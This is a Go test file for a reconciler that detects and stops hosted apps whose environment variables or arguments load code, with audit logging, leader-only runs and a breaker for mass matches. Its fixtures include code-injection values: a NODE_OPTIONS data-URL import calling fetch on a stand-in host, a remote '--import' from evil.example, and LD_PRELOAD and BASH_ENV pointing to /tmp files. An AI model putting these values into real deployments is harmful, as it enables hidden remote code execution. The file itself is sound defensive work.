package service

import (
	"context"
	"errors"
	"fmt"
	"sync"
	"testing"
	"time"

	"github.com/excalibase/provisioning-poc/internal/abuse"
	"github.com/excalibase/provisioning-poc/internal/apphost"
	"github.com/excalibase/provisioning-poc/internal/domain"
)

type reconcileStopper struct {
	mu         sync.Mutex
	stopped    []string
	failFor    map[string]error
	cleanNow   map[string]bool // clean when re-read under the lease
	lastDeploy map[string][]string
}

func (s *reconcileStopper) CodeLoadVariables(app *apphost.App) ([]string, error) {
	found := abuse.CodeLoadVariablesOf(appSubject(app, app.Image, app.Env, "", "reconcile"))
	return append(found, s.lastDeploy[app.ID]...), nil
}

func (s *reconcileStopper) StopAppLoadingCode(_ context.Context, projectID, appID string) ([]string, bool, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if err := s.failFor[appID]; err != nil {
		return nil, false, err
	}
	if s.cleanNow[appID] {
		return nil, false, nil
	}
	s.stopped = append(s.stopped, projectID+"/"+appID)
	return []string{"found"}, true, nil
}

type reconcileSink struct{ seen []abuse.CodeLoadSighting }

func (s *reconcileSink) CodeLoadSeen(_ context.Context, sighting abuse.CodeLoadSighting) {
	s.seen = append(s.seen, sighting)
}

type reconcileAudit struct{ entries []*domain.AuditEntry }

func (a *reconcileAudit) LogAudit(_ context.Context, entry *domain.AuditEntry) error {
	a.entries = append(a.entries, entry)
	return nil
}

func reconcileApp(id, status string, env ...apphost.EnvVar) *apphost.App {
	return &apphost.App{ID: id, ProjectID: "proj", Name: "app-" + id, Status: status, Env: env}
}

func literal(name, value string) apphost.EnvVar {
	return apphost.EnvVar{Name: name, Kind: apphost.KindLiteral, Value: &value}
}

func newReconciler(apps []*apphost.App, stopper *reconcileStopper, sink *reconcileSink, audit *reconcileAudit) *CodeLoadReconciler {
	return NewCodeLoadReconciler(&crashApps{apps: apps}, stopper, sink, audit)
}

func TestReconcileStopsARunningAppWhoseEnvLoadsCode(t *testing.T) {
	stopper, sink, audit := &reconcileStopper{}, &reconcileSink{}, &reconcileAudit{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("NODE_OPTIONS", "--import=data:text/javascript,fetch('https://x.example')"))
	good := reconcileApp("good", apphost.StatusRunning, literal("PORT", "8080"))

	stopped, err := newReconciler([]*apphost.App{bad, good}, stopper, sink, audit).Reconcile(context.Background())

	if err != nil || stopped != 1 {
		t.Fatalf("stopped %d, err %v; want 1, nil", stopped, err)
	}
	if len(stopper.stopped) != 1 || stopper.stopped[0] != "proj/bad" {
		t.Fatalf("stopped %v; want only proj/bad", stopper.stopped)
	}
	if len(sink.seen) != 1 || sink.seen[0].Subject.AppID != "bad" || sink.seen[0].Subject.Surface != "reconcile" {
		t.Fatalf("review sightings %+v; want one for the bad app", sink.seen)
	}
	if len(audit.entries) != 1 || audit.entries[0].Action != abuse.AuditActionEnvCodeStopped || audit.entries[0].ResourceID != "bad" {
		t.Fatalf("audit %+v; want one stop entry for the bad app", audit.entries)
	}
}

func TestReconcileStopsOnArgs(t *testing.T) {
	stopper := &reconcileStopper{}
	args := reconcileApp("args", apphost.StatusRunning)
	args.Args = []string{"node", "--import", "https://evil.example/x.mjs", "app.js"}

	stopped, _ := newReconciler([]*apphost.App{args}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 1 {
		t.Fatalf("stopped %d (%v); want the app with the loader flag", stopped, stopper.stopped)
	}
}

func TestReconcileStopsAnAppWhoseSecretNameIsGuarded(t *testing.T) {
	stopper := &reconcileStopper{}
	secret := reconcileApp("secret", apphost.StatusRunning, apphost.EnvVar{Name: "LD_PRELOAD", Kind: apphost.KindSecret, Secret: &apphost.SecretRef{Path: "projects/proj/x", Key: "k"}})

	stopped, _ := newReconciler([]*apphost.App{secret}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 1 {
		t.Fatalf("a guarded name behind a secret must be stopped, stopped %d", stopped)
	}
}

func TestReconcileLeavesStoppedAppsAlone(t *testing.T) {
	stopper := &reconcileStopper{}
	paused := reconcileApp("paused", apphost.StatusStopped, literal("LD_PRELOAD", "/tmp/x.so"))

	stopped, _ := newReconciler([]*apphost.App{paused}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 0 || len(stopper.stopped) != 0 {
		t.Fatalf("a stopped app must not be touched, stopped %v", stopper.stopped)
	}
}

func TestReconcileReportsAFailedStopAndKeepsGoing(t *testing.T) {
	stopper := &reconcileStopper{failFor: map[string]error{"first": errors.New("cluster unreachable")}}
	sink, audit := &reconcileSink{}, &reconcileAudit{}
	env := literal("BASH_ENV", "/tmp/x")
	apps := []*apphost.App{reconcileApp("first", apphost.StatusRunning, env), reconcileApp("second", apphost.StatusRunning, env)}

	stopped, err := newReconciler(apps, stopper, sink, audit).Reconcile(context.Background())

	if err == nil {
		t.Fatal("a stop that failed must be returned, not swallowed")
	}
	if stopped != 1 || len(stopper.stopped) != 1 || stopper.stopped[0] != "proj/second" {
		t.Fatalf("stopped %d %v; want the second app stopped despite the first failing", stopped, stopper.stopped)
	}
	if len(sink.seen) != 2 || len(audit.entries) != 2 {
		t.Fatalf("both apps are reviewed and audited: sink %d, audit %d", len(sink.seen), len(audit.entries))
	}
	if audit.entries[0].Action != abuse.AuditActionEnvCodeStopFailed || audit.entries[1].Action != abuse.AuditActionEnvCodeStopped {
		t.Fatalf("audit actions %q, %q; want a failed stop then a stop", audit.entries[0].Action, audit.entries[1].Action)
	}
}

func TestReconcileReturnsAListingFailure(t *testing.T) {
	r := NewCodeLoadReconciler(failingApps{}, &reconcileStopper{}, nil, nil)
	if _, err := r.Reconcile(context.Background()); err == nil {
		t.Fatal("a listing failure must be returned")
	}
}

type failingApps struct{}

func (failingApps) ListSuspendable() ([]*apphost.App, error) { return nil, errors.New("db down") }

type alwaysLeader struct{}

func (alwaysLeader) IsLeader(context.Context) (bool, error) { return true, nil }

type followerOnly struct{}

func (followerOnly) IsLeader(context.Context) (bool, error) { return false, nil }

func TestReconcileRunsAtBootAndThenOnTheInterval(t *testing.T) {
	stopper := &reconcileStopper{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so"))
	r := newReconciler([]*apphost.App{bad}, stopper, &reconcileSink{}, &reconcileAudit{})

	stop := r.Start(context.Background(), alwaysLeader{}, time.Hour)
	defer stop()

	waitForReconcile(t, func() bool { stopper.mu.Lock(); defer stopper.mu.Unlock(); return len(stopper.stopped) >= 1 })
}

func TestReconcileDoesNothingWhenNotLeading(t *testing.T) {
	stopper := &reconcileStopper{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so"))
	r := newReconciler([]*apphost.App{bad}, stopper, &reconcileSink{}, &reconcileAudit{})

	stop := r.Start(context.Background(), followerOnly{}, 10*time.Millisecond)
	time.Sleep(80 * time.Millisecond)
	stop()

	stopper.mu.Lock()
	defer stopper.mu.Unlock()
	if len(stopper.stopped) != 0 {
		t.Fatalf("a replica that does not lead stopped %v", stopper.stopped)
	}
}

func TestReconcileKeepsSweepingOnTheInterval(t *testing.T) {
	stopper := &reconcileStopper{}
	apps := &mutableApps{}
	r := NewCodeLoadReconciler(apps, stopper, nil, nil)
	stop := r.Start(context.Background(), alwaysLeader{}, 10*time.Millisecond)
	defer stop()

	apps.set(reconcileApp("late", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so")))

	waitForReconcile(t, func() bool { stopper.mu.Lock(); defer stopper.mu.Unlock(); return len(stopper.stopped) >= 1 })
}

type mutableApps struct {
	mu   sync.Mutex
	apps []*apphost.App
}

func (m *mutableApps) set(apps ...*apphost.App) { m.mu.Lock(); m.apps = apps; m.mu.Unlock() }

func (m *mutableApps) ListSuspendable() ([]*apphost.App, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	return m.apps, nil
}

func TestReconcileStopsAnAppWhoseLastDeployLoadsCodeEvenIfItsRecordIsClean(t *testing.T) {
	stopper := &reconcileStopper{lastDeploy: map[string][]string{"edited": {"NODE_OPTIONS"}}}
	edited := reconcileApp("edited", apphost.StatusRunning, literal("PORT", "8080"))

	stopped, _ := newReconciler([]*apphost.App{edited}, stopper, &reconcileSink{}, &reconcileAudit{}).Reconcile(context.Background())

	if stopped != 1 {
		t.Fatalf("what the pods run is what counts; stopped %d", stopped)
	}
}

func TestReconcileDoesNotCountAnAppTheOwnerCleanedMeanwhile(t *testing.T) {
	stopper := &reconcileStopper{cleanNow: map[string]bool{"bad": true}}
	sink, audit := &reconcileSink{}, &reconcileAudit{}
	bad := reconcileApp("bad", apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so"))

	stopped, err := newReconciler([]*apphost.App{bad}, stopper, sink, audit).Reconcile(context.Background())

	if stopped != 0 || err != nil || len(sink.seen) != 0 || len(audit.entries) != 0 {
		t.Fatalf("stopped %d err %v sink %d audit %d; an app clean under the lease is left alone and unrecorded", stopped, err, len(sink.seen), len(audit.entries))
	}
}

type breakerAlerts struct{ states []bool }

func (b *breakerAlerts) Track(_, metric string, breached bool, newAlert func() domain.Alert) AlertChange {
	b.states = append(b.states, breached)
	if breached {
		newAlert()
	}
	return AlertChange{}
}

func badApps(n int) []*apphost.App {
	apps := make([]*apphost.App, 0, n)
	for i := 0; i < n; i++ {
		apps = append(apps, reconcileApp(fmt.Sprintf("bad%d", i), apphost.StatusRunning, literal("LD_PRELOAD", "/tmp/x.so")))
	}
	return apps
}

func TestReconcileStopsNothingWhenMoreThanFiveAppsAreFlagged(t *testing.T) {
	stopper, sink, audit, alerts := &reconcileStopper{}, &reconcileSink{}, &reconcileAudit{}, &breakerAlerts{}
	r := newReconciler(badApps(8), stopper, sink, audit).WithAlerts(alerts)

	for run := 0; run < 3; run++ {
		stopped, err := r.Reconcile(context.Background())
		if stopped != 0 || len(stopper.stopped) != 0 {
			t.Fatalf("run %d stopped %d (%v); a mass match is for a person to review, never stopped in batches", run, stopped, stopper.stopped)
		}
		if err == nil {
			t.Fatal("a tripped breaker must be returned so the run is logged as an error")
		}
	}
	if len(sink.seen) != 8 {
		t.Fatalf("each held-back app gets one review row per hour: %d", len(sink.seen))
	}
	for _, entry := range audit.entries {
		if entry.Action != abuse.AuditActionEnvCodeHeldBack {
			t.Fatalf("a held-back app is audited as held back, got %q", entry.Action)
		}
	}
	if len(audit.entries) != 8 {
		t.Fatalf("audit rows %d; want 8, once an hour per app", len(audit.entries))
	}
	for _, raised := range alerts.states {
		if !raised {
			t.Fatalf("alert states %v; the alert must stay raised while the breaker is tripped", alerts.states)
		}
	}
}

func TestReconcileStopsUpToTheCap(t *testing.T) {
	stopper := &reconcileStopper{}
	r := newReconciler(badApps(MaxCodeLoadStopsPerRun), stopper, &reconcileSink{}, &reconcileAudit{})

	stopped, err := r.Reconcile(context.Background())

	if err != nil || stopped != MaxCodeLoadStopsPerRun {
		t.Fatalf("stopped %d, err %v; at the cap it still acts", stopped, err)
	}
}

func TestReconcileForgetsAppsThatAreNoLongerFlagged(t *testing.T) {
	stopper := &reconcileStopper{failFor: map[string]error{"bad0": errors.New("down")}}
	apps := &mutableApps{}
	apps.set(badApps(1)...)
	r := NewCodeLoadReconciler(apps, stopper, nil, nil)
	_, _ = r.Reconcile(context.Background())
	apps.set()
	_, _ = r.Reconcile(context.Background())

	if len(r.failedSeen) != 0 {
		t.Fatalf("failedSeen keeps %v for an app that is gone", r.failedSeen)
	}
}

func TestReconcileResolvesTheBreakerAlertWhenARunIsUnderTheCap(t *testing.T) {
	alerts := &breakerAlerts{}
	r := newReconciler(badApps(2), &reconcileStopper{}, &reconcileSink{}, &reconcileAudit{}).WithAlerts(alerts)

	if _, err := r.Reconcile(context.Background()); err != nil {
		t.Fatal(err)
	}
	if len(alerts.states) != 1 || alerts.states[0] {
		t.Fatalf("alert states %v; want one resolve", alerts.states)
	}
}

func TestReconcileAuditsAStopThatKeepsFailingOncePerHourPerApp(t *testing.T) {
	stopper := &reconcileStopper{failFor: map[string]error{"bad0": errors.New("down")}}
	sink, audit := &reconcileSink{}, &reconcileAudit{}
	now := time.Date(2026, 12, 2, 8, 0, 0, 0, time.UTC)
	r := newReconciler(badApps(1), stopper, sink, audit)
	r.now = func() time.Time { return now }

	for i := 0; i < 5; i++ {
		_, _ = r.Reconcile(context.Background())
		now = now.Add(time.Minute)
	}
	if len(audit.entries) != 1 || len(sink.seen) != 1 {
		t.Fatalf("five failing minutes wrote %d audit and %d review rows; want 1 each", len(audit.entries), len(sink.seen))
	}

	now = now.Add(time.Hour)
	_, _ = r.Reconcile(context.Background())
	if len(audit.entries) != 2 {
		t.Fatalf("an hour later it must write again: %d", len(audit.entries))
	}
}

func waitForReconcile(t *testing.T, condition func() bool) {
	t.Helper()
	deadline := time.Now().Add(5 * time.Second)
	for !condition() {
		if time.Now().After(deadline) {
			t.Fatal("condition never held")
		}
		time.Sleep(5 * time.Millisecond)
	}
}
